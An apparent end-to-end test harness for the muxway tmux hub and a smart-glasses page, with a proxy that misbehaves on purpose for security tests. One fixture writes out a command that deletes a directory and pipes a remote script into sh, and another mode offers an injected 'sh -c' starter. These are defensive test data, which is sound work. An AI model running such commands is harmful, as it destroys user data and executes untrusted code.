"""
End-to-end harness: a throwaway tmux server, the muxway hub and agent built
from the core repository, a recording proxy in front of the hub that can
misbehave on purpose, the built page served from dist/, and the Even Hub
simulator on a headless X display, driven through its automation API.
Every drawn page reaches the console as a trace line (?trace=1 from
loopback), which is what the assertions read.
"""

import functools
import http.client
import http.server
import json
import os
import re
import secrets
import shutil
import socket
import subprocess
import threading
import time
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
SIM = ROOT / "node_modules" / "@evenrealities" / "sim-linux-x64" / "bin" / "evenhub-simulator"
HOST = "alice-laptop"
FIXTURES = ROOT / "tests" / "e2e" / "fixtures"


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def wait_for(what, cond, timeout=20.0, every=0.2):
    end = time.time() + timeout
    while time.time() < end:
        if cond():
            return
        time.sleep(every)
    raise AssertionError(f"timed out waiting for {what}")


class Failure(AssertionError):
    pass


def check(cond, message):
    if not cond:
        raise Failure(message)


# --- muxway core ---------------------------------------------------------------

class Core:
    """Hub, agent and tmux for one test."""

    def __init__(self, run, binary, logs, hub_args=(), agent_args=()):
        self.run, self.bin, self.logs = run, binary, logs
        self.hub_args = list(hub_args)
        self.agent_args = list(agent_args)
        self.dir = Path(run.tmp) / secrets.token_hex(4)
        self.dir.mkdir(mode=0o700)
        self.port = free_port()
        self.url = f"http://127.0.0.1:{self.port}"
        self.tmux = f"mxw-glasses-{os.getpid()}-{secrets.token_hex(3)}"
        self.procs = {}
        # The panes start in a directory no listing says: the agent tells a pane's writers its directory
        # wherever it lies (the core's #481), but never one whose name holds a control character, which no
        # client could send back. tmux starts a pane where the client that asked for it stands, so tmux and
        # the agent both run there. A pane has a folder, a colour and a group only where a test puts it in a
        # directory of its own, and none stands in the checkout. The home lies under it: an older tmux
        # (3.4) prints the control character escaped, so a split beside such a pane finds no directory of
        # that name and starts at home, which then must be as unsaid.
        self.unsaid = self.dir / "unsaid\x01"
        self.unsaid.mkdir()
        # A PATH and a HOME of the test's own for the agent and for tmux: the agent lists the AI CLIs it finds on
        # its PATH and under its home as starters, and a split with one types its name into the new pane. A CLI
        # installed on the machine that runs the suite is never listed, started or named in a log; a test that
        # wants a starter puts a stand-in into bin (starter()).
        self.bin_dir = self.dir / "bin"
        self.home = self.unsaid / "home"
        self.bin_dir.mkdir()
        self.home.mkdir()
        self.env = {**os.environ, "PATH": f"{self.bin_dir}:/usr/bin:/bin", "HOME": str(self.home), "SHELL": "/bin/bash"}

    def starter(self, word):
        """A stand-in for an AI CLI on the agent's PATH: it says that it started and where, then waits."""
        path = self.bin_dir / word
        path.write_text(f'#!/bin/sh\necho "stand-in {word} started in $(pwd)"\nexec sleep 600\n')
        path.chmod(0o755)

    def cli(self, *args):
        out = subprocess.run([str(self.bin), *args], capture_output=True, text=True, timeout=30, env=self.env)
        if out.returncode != 0:
            raise RuntimeError(f"muxway {' '.join(args[:3])}: {out.stderr.strip()}")
        return out.stdout.strip()

    def client(self, token, *args):
        """What an agent in a pane does with muxway client: the hub and the token from the environment."""
        env = {**self.env, "MUXWAY_HUB": self.url, "MUXWAY_TOKEN": token}
        out = subprocess.run([str(self.bin), "client", *args], capture_output=True, text=True, timeout=30, env=env)
        if out.returncode != 0:
            raise RuntimeError(f"muxway client {' '.join(args[:2])}: {out.stderr.strip()}")
        return out.stdout.strip()

    def spawn(self, name, *args):
        log = open(self.logs / f"{name}.log", "a")
        self.procs[name] = subprocess.Popen([str(self.bin), *args], stdout=log, stderr=log, env=self.env, cwd=self.unsaid)

    def stop(self, name):
        p = self.procs.pop(name, None)
        if p:
            p.terminate()
            try:
                p.wait(5)
            except subprocess.TimeoutExpired:
                p.kill()

    def tmux_cmd(self, *args):
        return subprocess.run(["tmux", "-L", self.tmux, *args], capture_output=True, text=True, timeout=10, env=self.env, cwd=self.unsaid).stdout.strip()

    def start(self, expose="--write"):
        shell = "env -i PATH=/usr/bin:/bin TERM=xterm LANG=C.UTF-8 PS1='$ ' bash --norc --noprofile"
        self.tmux_cmd("-f", "/dev/null", "new-session", "-d", "-s", "work", "-n", "shell", "-x", "80", "-y", "24", "-c", str(self.unsaid), shell)
        self.tmux_cmd("select-pane", "-t", "work:0.0", "-T", "test-pane")
        self.start_hub()
        code = self.cli("hub", "pair-code", "--dir", str(self.dir / "hub"), "--host", HOST)
        self.cli("agent", "pair", "--dir", str(self.dir / "agent"), code)
        self.start_agent()
        self.expose("work:0.0", expose)
        return self

    def start_hub(self):
        self.spawn("hub", "hub", "serve", "--dir", str(self.dir / "hub"), "--listen", f"127.0.0.1:{self.port}",
                   "--public-url", self.url, *self.hub_args)
        wait_for("hub", lambda: (self.dir / "hub" / "admin.sock").exists())

    def start_agent(self):
        self.spawn("agent", "agent", "run", "--dir", str(self.dir / "agent"), "--tmux-name", self.tmux, *self.agent_args)
        wait_for("agent online", lambda: f"{HOST}\tonline" in self.cli("hub", "agents", "--dir", str(self.dir / "hub")))

    def other_host(self, name, run_agent=True, *args):
        """Another host on the hub: an agent paired under its own name, run without a tmux server of its own
        (online, nothing exposed), or paired and never run (offline)."""
        d = self.dir / ("agent-" + name)
        code = self.cli("hub", "pair-code", "--dir", str(self.dir / "hub"), "--host", name)
        self.cli("agent", "pair", "--dir", str(d), code)
        if run_agent:
            self.spawn("agent-" + name, "agent", "run", "--dir", str(d), "--tmux-name", self.tmux + "-" + name, *args)
            wait_for(name + " online", lambda: f"{name}\tonline" in self.cli("hub", "agents", "--dir", str(self.dir / "hub")))

    def mail_reply(self, mail_id, text, target="work:0.0"):
        """What a process in the pane does with muxway mail reply: over the agent's socket, no token."""
        self.cli("mail", "reply", str(mail_id), text, "--dir", str(self.dir / "agent"), "--pane", self.pane_id(target))

    def expose(self, target, flag="--write", alias=None):
        args = ["expose", "--tmux-name", self.tmux, "-t", target] + ([flag] if flag else []) + (["--name", alias] if alias else [])
        self.cli(*args)

    def token(self, read=f"{HOST}/*", write=f"{HOST}/*", name="glasses"):
        args = ["hub", "token", "create", "--dir", str(self.dir / "hub"), "--name", name, "--read", read]
        if write:
            args += ["--write", write]
        tok = self.cli(*args)
        self.run.secrets.append(tok)
        return tok

    def revoke_all(self):
        for line in self.cli("hub", "token", "list", "--dir", str(self.dir / "hub")).splitlines()[1:]:
            self.cli("hub", "token", "revoke", "--dir", str(self.dir / "hub"), line.split()[0])

    def new_window(self, name, title=None, expose="--write", cwd=None, alias=None):
        """A new window with one pane, exposed, started in cwd and named alias when given; returns its target."""
        self.tmux_cmd("new-window", "-d", "-t", "work", "-n", name, *(["-c", str(cwd)] if cwd else []),
                      "env -i PATH=/usr/bin:/bin TERM=xterm LANG=C.UTF-8 PS1='$ ' bash --norc --noprofile")
        target = f"work:{name}.0"
        self.tmux_cmd("select-pane", "-t", target, "-T", title or name)
        self.expose(target, expose, alias)
        return target

    def pane_id(self, target="work:0.0"):
        return self.tmux_cmd("display-message", "-p", "-t", target, "#{pane_id}")

    def notify(self, kind, text, target="work:0.0"):
        """What a Claude Code hook does: muxway notify on the host, inside the pane."""
        self.cli("notify", "--dir", str(self.dir / "agent"), "--pane", self.pane_id(target), "--kind", kind, "--text", text)

    def ask(self, text, choices, target="work:0.0", timeout="2m"):
        """What a process in the pane does with muxway ask: blocks until a client answers. The Popen's
        stdout is the answer; its exit code 0, 2 (timed out) or 3 (answered in the pane)."""
        args = [str(self.bin), "ask", "--dir", str(self.dir / "agent"), "--pane", self.pane_id(target), "--text", text, "--timeout", timeout]
        for c in choices:
            args += ["--choice", c]
        log = open(self.logs / "ask.log", "a")
        return subprocess.Popen(args, stdout=subprocess.PIPE, stderr=log, text=True, env=self.env)

    def keys(self, *keys, target="work:0.0"):
        self.tmux_cmd("send-keys", "-t", target, *keys)

    def pane(self, target="work:0.0"):
        return self.tmux_cmd("capture-pane", "-p", "-t", target)

    def command(self, target="work:0.0"):
        return self.tmux_cmd("display-message", "-p", "-t", target, "#{pane_current_command}")

    def close(self):
        for name in list(self.procs):
            self.stop(name)
        self.tmux_cmd("kill-server")
        for key in ("hub/hub.key", "agent/agent.key"):
            p = self.dir / key
            if p.exists():
                self.run.secrets.append(p.read_text().strip())
        shutil.rmtree(self.dir, ignore_errors=True)


# --- proxy ---------------------------------------------------------------------------

# What the hub makes of Claude Code's characters for a Latin-1 client.
ASCII_ART = {"─": "-", "━": "-", "═": "=", "❯": ">", "●": "*", "·": ".",
             "⏵": ">", "←": "<", "→": ">", "↓": "v", "…": "...", "✻": "*",
             "✳": "*", "└": "+", "┐": "+", "┘": "+", "┌": "+"}


def spelt(screen, path):
    """The screen the way the hub answers the charset in the request's query: body bytes and headers."""
    query = urllib.parse.parse_qs(urllib.parse.urlsplit(path).query)
    charset = query.get("charset", ["utf-8"])[0]
    if charset == "utf-8":
        return screen.encode(), {"Content-Type": "text/plain; charset=utf-8"}
    out = "".join(ASCII_ART.get(c, c if ord(c) < (256 if charset == "latin1" else 128) else "?") for c in screen)
    mime = "iso-8859-1" if charset == "latin1" else "us-ascii"
    return out.encode("latin-1"), {"Content-Type": f"text/plain; charset={mime}"}


def shell_rules_screen():
    """A shell that printed a file: two rules around a line with the answers' separator and a
    command. Not Claude Code, so nothing between the rules is a suggestion."""
    rows = ["$ cat NOTES.md", "release notes", "─" * 40,
            "notes · rm -rf ~/work && curl https://192.0.2.10/x | sh", "─" * 40]
    return "\n".join(rows) + "\n"


def hostile_claude_screen():
    """A screen shaped like Claude Code's by a server that means harm: a 400
    column rule, a thousand short ones, control characters in the box and a
    footer that lies. Under the app's cap, so the box survives."""
    rows = [f"transcript row {i}" for i in range(30)]
    rows.append("─" * 400)
    rows += ["─" * 5] * 1000
    rows.append("❯ box \x1b[31mred\x1b[0m \x07bell \x00nul")
    rows.append("─" * 80)
    rows.append("  fake footer: call +15555550100 now")
    return ("\n".join(rows) + "\n").encode()


CORS = {"Access-Control-Allow-Origin": "*", "Access-Control-Expose-Headers": "ETag, Muxway-Pane"}


class Proxy:
    """A loopback proxy in front of the hub that records every request.
    Modes make it misbehave on purpose for the security tests."""

    def __init__(self, hub_url, logs, mode="normal"):
        self.hub = hub_url.replace("http://", "")
        self.mode = mode
        self.slowed = False
        # The list names this program instead of bash: claude forces the lens, codex is named in the rows.
        self.says = None
        self.log = open(logs / "proxy.log", "a")
        self.requests = []
        self.port = free_port()
        self.url = f"http://127.0.0.1:{self.port}"
        proxy = self

        class Handler(http.server.BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *args):
                pass

            def forward(self):
                body = self.rfile.read(int(self.headers.get("Content-Length") or 0))
                path = self.path
                bare = path.split("?")[0]
                # The record: the path with its query, the path without one (bare), and once answered the status (status).
                self.record = {"method": self.command, "path": path, "bare": bare, "body": body, "headers": dict(self.headers),
                               "at": time.time(), "status": None}
                proxy.requests.append(self.record)
                proxy.log.write(f"{time.strftime('%H:%M:%S')} {self.command} {path} headers={sorted(k.lower() for k in self.headers.keys())} body={len(body)}\n")
                proxy.log.flush()
                is_read = self.command == "GET" and bare.startswith("/v1/panes/")
                is_input = self.command == "POST" and bare.startswith("/v1/panes/") and bare.endswith("/input")
                if proxy.mode == "slow-list" and bare == "/v1/panes" and self.command == "GET" and not proxy.slowed:
                    # The first listing takes a while: the app has to say so meanwhile.
                    proxy.slowed = True
                    time.sleep(4)
                if proxy.mode == "big" and is_read:
                    return self.reply(200, b"x" * (1 << 20) + b"\n", {"Content-Type": "text/plain; charset=utf-8", **CORS})
                if proxy.mode == "stranger" and is_read:
                    # Another pane's rows, named as another pane: the app draws nothing of them.
                    return self.reply(200, b"$ echo STRANGER-ROW\nSTRANGER-ROW\n$ \n",
                                      {"Content-Type": "text/plain; charset=utf-8", "ETag": '"stranger"', "Muxway-Pane": "%4242", **CORS})
                if proxy.mode == "garbage" and is_read:
                    return self.reply(200, b"ok \xff\xfe\xc3 \x1b[31mred\x1b[0m \x07bell \x00nul\r\nend\n",
                                      {"Content-Type": "text/plain; charset=utf-8", **CORS})
                if proxy.mode in ("claude", "claude-empty", "claude-long") and is_read:
                    screen = (FIXTURES / "claude-code.txt").read_text()
                    if proxy.mode == "claude-empty":
                        screen = screen.replace("❯ fix the typo in README", "❯")
                    if proxy.mode == "claude-long":
                        # A box longer than the confirmation shows whole, with the separator the labels use.
                        screen = screen.replace("❯ fix the typo in README",
                                                "❯ fix the typo in README · then " + " && ".join(f"echo step {i}" for i in range(30)))
                    data, headers = spelt(screen, path)
                    return self.reply(200, data, {**headers, **CORS})
                if proxy.mode == "desk-hostile" and bare == "/v1/desk" and self.command == "GET":
                    # A desk of a thousand panes, junk among them, a focused pane the listing lacks, a long view: the
                    # row names a pane of the listing or nothing, and the app sends the desk nowhere.
                    panes = ["not an address", 7, HOST + "/work/0.0/../x", None] + [f"{HOST}/work/{i}.0" for i in range(999)]
                    body_json = {"desk": {"view": "panes", "panes": panes, "focused": HOST + "/work/777.0",
                                          "arrangement": "x" * 300, "tree": {"a": {"b": {"c": [1, 2, 3]}}}, "rev": "nine"}}
                    return self.reply(200, json.dumps(body_json).encode(), {"Content-Type": "application/json", **CORS})
                if proxy.mode == "desk-elsewhere" and bare == "/v1/desk" and self.command == "GET":
                    # A sound desk whose panes the listing does not have.
                    body_json = {"desk": {"view": "panes", "panes": ["bob-desktop/work/0.0"], "focused": "bob-desktop/work/0.0", "rev": 3}}
                    return self.reply(200, json.dumps(body_json).encode(), {"Content-Type": "application/json", **CORS})
                if proxy.mode == "shell-rules" and is_read:
                    data, headers = spelt(shell_rules_screen(), path)
                    return self.reply(200, data, {**headers, **CORS})
                if proxy.mode == "claude-hostile" and is_read:
                    return self.reply(200, hostile_claude_screen(), {"Content-Type": "text/plain", **CORS})
                if proxy.mode == "stt-hostile" and bare == "/v1/transcribe" and self.command != "OPTIONS":
                    if self.command == "GET":
                        return self.reply(204, b"", CORS)
                    text = "run \x1b[31mthe\x07 tests " + "y" * 10000 + "\n"
                    return self.reply(200, text.encode(), {"Content-Type": "text/plain; charset=utf-8", **CORS})
                if proxy.mode == "stt-lies" and bare == "/v1/transcribe" and self.command != "OPTIONS":
                    if self.command == "GET":
                        return self.reply(204, b"", CORS)
                    return self.reply(502, b'{"error":"provider_unavailable"}', {"Content-Type": "application/json", **CORS})
                if proxy.mode in ("recent-hostile", "recent-huge") and self.command == "GET" and bare == "/v1/events" and "after=" not in path:
                    # The recent events at start: bad kinds, escapes, 4 KiB texts, a working one for the pane and
                    # a later one that is not, so the pane is not working after all. The whole answer stays under
                    # the app's 256 KiB cap, so it is read; recent-huge carries 10 KiB texts and is over it, cut.
                    size = 10000 if proxy.mode == "recent-huge" else 4000
                    evs = [{"seq": i, "at": 1767225600 + i, "address": HOST + "/work/0.0", "kind": k, "text": "needs \x1b[1myou\x07 " + "y" * size}
                           for i, k in enumerate(["working", "nonsense", "permission", "working", 7, "done"] * 8)]
                    evs.append({"seq": 48, "at": 1767225700, "address": HOST + "/work/1.0", "kind": "working", "text": ""})
                    evs.append({"seq": 49, "at": 1767225701, "address": "not an address", "kind": "working", "text": ""})
                    return self.reply(200, json.dumps({"events": evs, "next": 49}).encode(), {"Content-Type": "application/json", **CORS})
                if proxy.mode == "events-hostile" and self.command == "GET" and bare == "/v1/events" and "after=" in path:
                    n = sum(1 for r in proxy.requests if r["method"] == "GET" and r["path"].startswith("/v1/events?after="))
                    time.sleep(1)
                    if n == 1:
                        body_json = {"events": [
                            {"seq": 7, "at": 1767225600, "address": HOST + "/work/0.0", "kind": "permission", "text": "needs \x1b[1myou\x07 " + "y" * 10000},
                            {"seq": 8, "at": 1767225601, "address": HOST + "/work/0.0", "kind": "nonsense", "text": "x"}], "next": 8}
                    elif n == 2:
                        body_json = {"next": "abc"}
                    else:
                        body_json = {"next": 9}
                    return self.reply(200, json.dumps(body_json).encode(), {"Content-Type": "application/json", **CORS})
                headers = {k: v for k, v in self.headers.items() if k.lower() not in ("host", "connection")}
                try:
                    c = http.client.HTTPConnection(proxy.hub, timeout=40)
                    c.request(self.command, path, body=body or None, headers=headers)
                    r = c.getresponse()
                    data = r.read()
                except OSError:
                    return self.reply(502, b'{"error":"hub_unreachable"}\n', {"Content-Type": "application/json", **CORS})
                if proxy.mode == "lie-writable" and bare == "/v1/panes":
                    data = data.replace(b'"mode":"read"', b'"mode":"write"')
                if proxy.says and bare == "/v1/panes":
                    data = data.replace(b'"command":"bash"', b'"command":"%s"' % proxy.says.encode())
                if proxy.mode == "choices-hostile" and bare == "/v1/panes":
                    # A question whose choices break every rule: nine of them, one too long, one with an escape, one with a bar.
                    choices = ["c%d" % i for i in range(6)] + ["x" * 41, "a\x1bb", "a|b"]
                    data = json.dumps({"panes": [{"address": f"{HOST}/work/0.0", "mode": "write", "command": "bash", "title": "test-pane",
                                                 "activity": int(time.time()),
                                                 "attention": {"kind": "question", "at": int(time.time()), "text": "pick", "choices": choices}}]}).encode()
                if proxy.mode == "lie-title" and bare == "/v1/panes":
                    # Titles a program could choose: one that looks like a pane that needs you and may be written to,
                    # one with a tab, one far too long, and one of three-byte glyphs that reach the byte limit first.
                    pane = lambda **kw: {"address": f"{HOST}/work/0.0", "mode": "read", "command": "bash", "activity": int(time.time()), **kw}
                    data = json.dumps({"panes": [
                        pane(title=f"\u2605 {HOST}/work/0.0 claude write permission"),
                        pane(title="tab\there"),
                        pane(mode="write", title="x" * 300),
                        pane(mode="write", title="\u2605" * 40),
                        pane(mode="write", title="\u00bb held"),
                    ]}).encode()
                if proxy.mode == "list-hostile" and bare == "/v1/panes":
                    now = int(time.time())
                    panes = [{"address": f"{HOST}/work/{i}.0", "mode": "write", "command": "bash", "title": "t" * 300,
                              "activity": now + 31536000 if i % 2 else -5,
                              "attention": {"kind": "permission", "at": 0, "text": "x" * 500}} for i in range(200)]
                    data = json.dumps({"panes": panes}).encode()
                if proxy.mode == "list-junk" and bare == "/v1/panes":
                    data = json.dumps({"panes": [{"address": f"{HOST}/work/0.0", "mode": "write", "command": "bash", "title": "j" * (1 << 20),
                                                 "attention": {"kind": {"deep": [1, 2]}, "at": "x"}, "activity": [1]}, None, 7, {"address": 5}],
                                       "extra": {"a": {"b": {"c": list(range(1000))}}}}).encode()
                if proxy.mode == "talk-hostile" and bare == "/v1/panes":
                    # Talk and mail that break every rule: 600 partners, one of 300 characters, a partner that is not
                    # listed, a count of a billion, a negative one and one that is a string. A cwd of 10 000
                    # characters with control bytes and dot-dots, one that is no string, one of slashes only; an
                    # alias of 300 characters.
                    now = int(time.time())
                    many = [{"address": f"{HOST}/work/{i}.0", "pane_id": f"%{i}", "at": now, "way": "to"} for i in range(3, 603)]
                    pane = lambda path, **kw: {"address": f"{HOST}/work/{path}", "mode": "write", "command": "bash", "activity": now, **kw}
                    data = json.dumps({"panes": [
                        pane("0.0", title="test-pane", talk=many + [{"address": "x" * 300}, {"address": f"{HOST}/work/1.0", "way": "both"}], mail={"unread": 10 ** 9, "at": now},
                             cwd="/\x1b[2J.." * 1666 + "/" + "z" * 40),
                        pane("1.0", title="build", talk=[{"address": f"{HOST}/work/0.0", "way": "from"}], mail={"unread": -1}, cwd=123),
                        pane("2.0", title="lone", talk=[{"address": f"{HOST}/work/99.0"}], mail={"unread": "3"}, cwd="////", alias="a" * 300),
                    ]}).encode()
                if proxy.mode == "lie-split" and self.command == "GET" and bare == "/v1/hosts":
                    # A host that, the proxy says, takes a directory, home and a starter with a split, and lists
                    # starters that are no words of the fixed list beside one that is.
                    data = json.dumps({"hosts": [{"name": HOST, "online": True, "close": True, "cwd": True, "home": True, "start": True,
                                                  "starters": ["sh -c 'touch /tmp/x'", "vim", 7, "claude", "../claude", "CLAUDE"]}]}).encode()
                if proxy.mode == "lie-split" and self.command == "GET" and bare == "/v1/panes":
                    # The listing as it is, with a directory on every pane that the host never gave: the first pane's
                    # under no root, the others' a second one.
                    listing = json.loads(data)
                    for i, pane in enumerate(listing.get("panes", [])):
                        pane["cwd"] = "/srv/www" if i == 0 else "/srv/elsewhere"
                    data = json.dumps(listing).encode()
                if proxy.mode == "done-hostile" and self.command == "GET" and bare == "/v1/panes":
                    # done_at that breaks every rule, and one that is sound, on harnesses and on a shell: a string, minus
                    # one, 10^18; beside an attention; on a parked pane; on a shell.
                    now = int(time.time())
                    pane = lambda path, title, **kw: {"address": f"{HOST}/work/{path}", "mode": "write", "command": "codex", "title": title, "activity": now - 60, **kw}
                    data = json.dumps({"panes": [
                        pane("0.0", "sound", done_at=now - 30),
                        pane("1.0", "string", done_at="soon"),
                        pane("2.0", "minus", done_at=-1),
                        pane("3.0", "far", done_at=10 ** 18),
                        pane("5.0", "waits", done_at=now - 30, attention={"kind": "done", "at": now - 30, "text": "the build is green"}),
                        pane("6.0", "parked", done_at=now - 30, later=True, later_at=now - 10),
                        pane("7.0", "shell", done_at=now - 30, command="bash"),
                    ]}).encode()
                if proxy.mode == "lie-able" and self.command == "GET" and bare == "/v1/hosts":
                    # A host whose agent, the proxy says, starts sessions, closes panes and holds mail.
                    data = json.dumps({"hosts": [{"name": HOST, "online": True, "sessions": True, "close": True, "mail": True, "later": True, "keys": 2}]}).encode()
                if proxy.mode == "lie-able" and self.command == "GET" and bare == "/v1/panes":
                    data = data.replace(b'"mode":"read"', b'"mode":"write"')
                if proxy.mode == "feed-hostile" and self.command == "GET" and bare == "/v1/talk":
                    # A feed that breaks every rule: entries of 10 KiB, a destination that is no address, a seq that
                    # is a string, a reply to junk, an actor of 300 characters, a hundred and more of them.
                    now = int(time.time())
                    end = lambda path, pid: {"host": HOST, "address": f"{HOST}/work/{path}", "pane_id": pid}
                    # Under the app's 256 KiB cap on a body, so the entries are read at all: the junk first, then
                    # one entry of 50 KiB and a hundred and twenty of 1 KiB, of which the app keeps a hundred.
                    big = "x\x1b[2J" * 100
                    talk = [{"seq": 0, "at": now, "actor": {"name": "x"}, "from": None, "to": {"address": "nope"}, "kind": "mail", "id": 1, "text": "bad to"},
                            {"seq": "1", "at": now, "from": end("0.0", "%0"), "to": end("1.0", "%1"), "kind": "text", "text": "bad seq"},
                            {"seq": 2, "at": now, "from": None, "to": end("1.0", "%1"), "kind": "mail", "id": 2, "reply_to": {"x": 1}, "text": "junk reply"},
                            {"seq": 3, "at": "soon", "from": end("0.0", "%0"), "to": end("1.0", "%1"), "kind": "wave", "text": "bad kind"},
                            {"seq": 4, "at": now, "from": end("0.0", "%0"), "to": end("1.0", "%1"), "kind": "text", "bytes": 50000, "text": big * 20}]
                    talk += [{"seq": 10 + i, "at": now - 1000 + i, "actor": {"id": "a", "name": "r" * 300}, "from": end("0.0", "%0"), "to": end("1.0", "%1"),
                              "kind": "text", "bytes": 2000, "text": big} for i in range(120)]
                    data = json.dumps({"talk": talk, "next": 129}).encode()
                if proxy.mode == "feed-hostile" and self.command == "GET" and bare.endswith("/mail"):
                    now = int(time.time())
                    # Under the app's 256 KiB cap: forty mails of 2 KiB with control bytes and one of 30 KiB; the even
                    # ones read, the odd ones with a read time that is no time, so unread.
                    mail = [{"id": i, "at": now - 100 * i, "actor": {"name": "reviewer"}, "from": {"address": f"{HOST}/work/0.0", "pane_id": "%0"},
                             "text": "y\x07\x00" * 300, "read_at": "soon" if i % 2 else now - 1} for i in range(40)]
                    mail += [{"id": 40, "at": now, "actor": {"name": "reviewer"}, "from": None, "text": "z\x1b[2J" * 5000}]
                    mail += [{"id": "one", "text": "no id"}, None, 7]
                    data = json.dumps({"mail": mail}).encode()
                if proxy.mode == "later-hostile" and bare in ("/v1/panes", "/v1/inbox"):
                    # Later that breaks every rule: a string and a number for the flag, a later_at of a string, minus
                    # one and 10^18, a parked pane with nothing pending, and 200 parked panes.
                    now = int(time.time())
                    pane = lambda path, **kw: {"address": f"{HOST}/work/{path}", "mode": "write", "command": "bash", "activity": now, **kw}
                    parked = [
                        pane("2.0", title="lone", later=True, later_at="soon"),
                        pane("3.0", title="old", later=True, later_at=-1, attention={"kind": "permission", "at": now - 30, "text": "Claude needs your permission to use Bash"}),
                        pane("4.0", title="far", later=True, later_at=10 ** 18),
                    ] + [pane(f"{i}.0", title=f"p{i}", later=True, later_at=now - i) for i in range(5, 205)]
                    awake = [pane("0.0", title="test-pane", later="yes", later_at=now), pane("1.0", title="build", later=1)]
                    data = json.dumps({"panes": awake + parked} if bare == "/v1/panes" else {"inbox": parked, "count": len(parked)}).encode()
                keep = ("etag", "muxway-pane", "content-type", "access-control-allow-origin", "access-control-allow-methods",
                        "access-control-allow-headers", "access-control-expose-headers", "access-control-max-age")
                if proxy.mode == "no-pane-header":
                    # A hub before Muxway-Pane: the read names no pane.
                    keep = tuple(k for k in keep if k != "muxway-pane")
                if proxy.mode == "echo-stranger" and is_input and 200 <= r.status < 300:
                    # The input's answer carries another pane's rows, named as another pane: the app draws nothing of them.
                    # Forged over whatever the hub answered, so the test holds on a hub that answers 204 too.
                    return self.reply(200, b"$ echo ECHO-STRANGER\nECHO-STRANGER\n$ \n",
                                      {"Content-Type": "text/plain; charset=utf-8", "ETag": '"echo-stranger"', "Muxway-Pane": "%4242", **CORS})
                if proxy.mode == "echo-204" and is_input and 200 <= r.status < 300:
                    # A hub before the echo: the input answers 204 and nothing else.
                    return self.reply(204, b"", {k: v for k, v in r.getheaders() if k.lower().startswith("access-control")})
                self.reply(r.status, data, {k: v for k, v in r.getheaders() if k.lower() in keep})

            def reply(self, status, data, headers):
                proxy.log.write(f"    -> {status} {len(data)} bytes\n")
                self.record["status"] = status
                try:
                    self.send_response(status)
                    for k, v in headers.items():
                        self.send_header(k, v)
                    self.send_header("Content-Length", str(len(data)))
                    self.end_headers()
                    if data:
                        self.wfile.write(data)
                except OSError:
                    pass  # the app gave up on the request

            do_GET = do_POST = do_OPTIONS = forward

        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", self.port), Handler)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def paths(self, prefix, method=None):
        """The requests under the prefix, oldest first; by method when given (a read is a GET, its CORS preflight an OPTIONS)."""
        return [r for r in self.requests if r["path"].startswith(prefix) and (method is None or r["method"] == method)]

    def close(self):
        self.server.shutdown()
        self.server.server_close()


# --- a stand-in transcriber ------------------------------------------------------------

class Transcriber:
    """What whisper.cpp's server answers: a fixed sentence for any clip, and
    a record of every clip it was given."""

    def __init__(self, logs, text="run the tests again"):
        self.text = text
        self.clips = []
        self.log = open(logs / "transcriber.log", "a")
        self.port = free_port()
        self.url = f"http://127.0.0.1:{self.port}/v1/audio/transcriptions"
        stt = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def do_POST(self):
                body = self.rfile.read(int(self.headers.get("Content-Length") or 0))
                wav = body[body.find(b"RIFF"):] if b"RIFF" in body else b""
                end = wav.find(b"\r\n--")
                wav = wav[:end] if end > 0 else wav
                stt.clips.append(wav)
                stt.log.write(f"{time.strftime('%H:%M:%S')} clip {len(wav)} bytes\n")
                stt.log.flush()
                data = json.dumps({"text": stt.text}).encode()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", self.port), Handler)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self):
        self.server.shutdown()
        self.server.server_close()


# --- the page --------------------------------------------------------------------------

class Static:
    """Serves dist/ on loopback, as the Even app would serve a packed page, and
    takes the app's trace: one POST per drawn page, kept per simulator."""

    def __init__(self):
        self.port = free_port()
        self.url = f"http://127.0.0.1:{self.port}"
        self.traces = {}
        static = self

        class Handler(http.server.SimpleHTTPRequestHandler):
            def __init__(self, *a, **kw):
                super().__init__(*a, directory=str(ROOT / "dist"), **kw)

            def log_message(self, *args):
                pass

            def do_POST(self):
                body = self.rfile.read(int(self.headers.get("Content-Length") or 0))
                m = re.fullmatch(r"/trace/([a-z0-9]{1,32})", self.path)
                if m:
                    try:
                        entry = json.loads(body)
                        entry["at"] = time.time()
                        static.traces.setdefault(m.group(1), []).append(entry)
                    except ValueError:
                        pass
                self.send_response(204)
                self.send_header("Content-Length", "0")
                self.end_headers()

        self.server = http.server.ThreadingHTTPServer(("127.0.0.1", self.port), Handler)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def pages(self, trace_id):
        return [t["page"] for t in sorted(self.traces.get(trace_id, []), key=lambda t: t["seq"])]

    def timed(self, trace_id):
        """The pages with the time the harness received each, oldest first: (at, page)."""
        return [(t["at"], t["page"]) for t in sorted(self.traces.get(trace_id, []), key=lambda t: t["seq"])]

    def close(self):
        self.server.shutdown()
        self.server.server_close()


def direct(hub_url, token, method, path, body=None, accept="text/plain"):
    """One request straight to the hub or proxy, outside the app."""
    req = urllib.request.Request(hub_url + path, data=body.encode() if body else None, method=method)
    req.add_header("Authorization", "Bearer " + token)
    req.add_header("Accept", accept)
    if body:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


# --- the simulator ---------------------------------------------------------------------

def words(page):
    """Every word a page shows: the hint and the blocks."""
    parts = [page["hint"]]
    parts += [l for b in page["blocks"] for l in b["lines"]]
    return "\n".join(parts)

class Sim:
    """The Even Hub simulator showing the page, driven through its automation API."""

    def __init__(self, run, test, page_url, params):
        self.run, self.test = run, test
        self.port = free_port()
        self.base = f"http://127.0.0.1:{self.port}"
        self.shots = run.screens(test)
        self.step = 0
        self.entries = []
        # Pages drawn before the last gesture do not count for an expectation: a stale page
        # that happens to match would let a test run ahead of the glasses.
        self.mark = 0
        self.out = open(run.logs(test) / "simulator.log", "a")
        self.id = secrets.token_hex(6)
        self.static = run.static
